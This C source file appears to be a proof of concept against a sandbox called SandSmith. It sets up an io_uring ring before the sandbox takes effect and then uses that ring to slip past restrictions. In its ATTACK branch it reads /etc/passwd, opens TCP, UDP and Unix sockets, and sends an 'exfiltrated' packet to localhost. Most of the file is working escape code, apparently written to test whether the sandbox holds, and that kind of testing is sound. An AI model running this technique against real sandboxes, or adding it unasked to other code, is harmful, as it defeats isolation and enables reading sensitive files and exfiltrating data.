// io_uring vs SandSmith: a ring created during initialization, used after the transition.
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <fcntl.h>
#include <linux/io_uring.h>
#include <netinet/in.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/uio.h>
#include <sys/syscall.h>
#include <unistd.h>

static int ring;
static unsigned *sq_tail, *sq_mask, *sq_array, *cq_head, *cq_tail, *cq_mask;
static struct io_uring_sqe *sqes;
static struct io_uring_cqe *cqes;

static int submit(struct io_uring_sqe *in) {
    unsigned tail = *sq_tail, i = tail & *sq_mask;
    sqes[i] = *in; sq_array[i] = i;
    __atomic_store_n(sq_tail, tail + 1, __ATOMIC_RELEASE);
    if (syscall(__NR_io_uring_enter, ring, 1, 1, IORING_ENTER_GETEVENTS, NULL, 0) < 0) return -1000;
    unsigned head = *cq_head;
    int res = cqes[head & *cq_mask].res;
    __atomic_store_n(cq_head, head + 1, __ATOMIC_RELEASE);
    return res;
}

static int ring_open(const char *path) {
    struct io_uring_sqe s = {0};
    s.opcode = IORING_OP_OPENAT; s.fd = AT_FDCWD; s.addr = (unsigned long)path; s.open_flags = O_RDONLY;
    return submit(&s);
}

static int ring_read(int fd, char *buf, int n) {
    struct io_uring_sqe s = {0};
    s.opcode = IORING_OP_READ; s.fd = fd; s.addr = (unsigned long)buf; s.len = n; s.off = 0;
    return submit(&s);
}

int main(void) {
    struct io_uring_params p = {0};
    ring = syscall(__NR_io_uring_setup, 8, &p);
    if (ring < 0) { perror("io_uring_setup"); return 1; }
    char *sq = mmap(0, p.sq_off.array + p.sq_entries * 4, PROT_READ | PROT_WRITE, MAP_SHARED | MAP_POPULATE, ring, IORING_OFF_SQ_RING);
    char *cq = mmap(0, p.cq_off.cqes + p.cq_entries * sizeof(struct io_uring_cqe), PROT_READ | PROT_WRITE, MAP_SHARED | MAP_POPULATE, ring, IORING_OFF_CQ_RING);
    sqes = mmap(0, p.sq_entries * sizeof(struct io_uring_sqe), PROT_READ | PROT_WRITE, MAP_SHARED | MAP_POPULATE, ring, IORING_OFF_SQES);
    sq_tail = (unsigned *)(sq + p.sq_off.tail); sq_mask = (unsigned *)(sq + p.sq_off.ring_mask); sq_array = (unsigned *)(sq + p.sq_off.array);
    cq_head = (unsigned *)(cq + p.cq_off.head); cq_tail = (unsigned *)(cq + p.cq_off.tail); cq_mask = (unsigned *)(cq + p.cq_off.ring_mask);
    cqes = (struct io_uring_cqe *)(cq + p.cq_off.cqes);

    char buf[64];
    int fd = ring_open("/data/app.txt");             // initialization: warms an io-wq worker
    printf("init ring_open=%d\n", fd);
    getpgrp();                                        // the transition
    int legit = ring_open("/data/app.txt");           // serving: legitimate use of the ring
    printf("serve ring_open(/data/app.txt)=%d read=%d\n", legit, legit >= 0 ? ring_read(legit, buf, sizeof buf) : -1);
    if (getenv("ATTACK")) {
        int direct = open("/etc/passwd", O_RDONLY);
        int viaring = ring_open("/etc/passwd");
        int n = viaring >= 0 ? ring_read(viaring, buf, sizeof buf - 1) : -1;
        printf("ATTACK open(/etc/passwd)=%d ring_open(/etc/passwd)=%d read=%d %s\n", direct, viaring, n,
               n > 0 && !strncmp(buf, "root:", 5) ? "LEAKED" : "");
        struct io_uring_sqe s = {0};
        s.opcode = IORING_OP_SOCKET; s.fd = AF_INET; s.off = SOCK_STREAM;
        int sock = submit(&s);
        struct sockaddr_in a = {.sin_family = AF_INET, .sin_port = htons(9), .sin_addr.s_addr = htonl(0x7f000001)};
        int c = -1;
        if (sock >= 0) {
            struct io_uring_sqe k = {0};
            k.opcode = IORING_OP_CONNECT; k.fd = sock; k.addr = (unsigned long)&a; k.off = sizeof a;
            c = submit(&k);
        }
        printf("ATTACK direct socket=%d ring_socket=%d ring_connect=%d (-111 refused = reached the network)\n",
               (int)socket(AF_INET, SOCK_STREAM, 0), sock, c);
        struct io_uring_sqe u = {0};
        u.opcode = IORING_OP_SOCKET; u.fd = AF_INET; u.off = SOCK_DGRAM;
        int udp = submit(&u), sent = -1;
        if (udp >= 0) {
            char msg[] = "exfiltrated";
            struct iovec v = {msg, sizeof msg};
            struct msghdr h = {.msg_name = &a, .msg_namelen = sizeof a, .msg_iov = &v, .msg_iovlen = 1};
            struct io_uring_sqe m = {0};
            m.opcode = IORING_OP_SENDMSG; m.fd = udp; m.addr = (unsigned long)&h;
            sent = submit(&m);
        }
        printf("ATTACK ring_udp_socket=%d ring_udp_sendmsg=%d (>0 = packet sent)\n", udp, sent);
        struct io_uring_sqe x = {0};
        x.opcode = IORING_OP_SOCKET; x.fd = AF_UNIX; x.off = SOCK_STREAM;
        printf("ATTACK ring_unix_socket=%d\n", submit(&x));
    }
    return 0;
}
